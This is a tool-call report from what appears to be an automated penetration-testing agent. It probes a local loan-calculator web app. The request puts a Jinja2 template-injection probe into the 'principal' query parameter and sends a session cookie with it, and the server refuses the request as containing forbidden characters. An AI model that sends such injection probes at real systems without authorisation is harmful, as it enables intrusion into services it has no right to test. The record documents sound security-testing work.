# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_sum_and_url_for
- **Call ID**: 3JDGCQ25Qx7yWqe9tsMfpWD5qqt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%if sum(1 for c in 'hello') == 5%}{%print(1)%}{%endif%}{%if url_for is defined%}{%print(2)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (492 bytes):
GET /total_loan_payments?principal=%7B%25if+sum%281+for+c+in+%27hello%27%29+%3D%3D+5%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+url_for+is+defined%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 201ns, connect: 221.578µs, server: 1.96108ms, total: 2.65767ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-2942604852.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:41:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
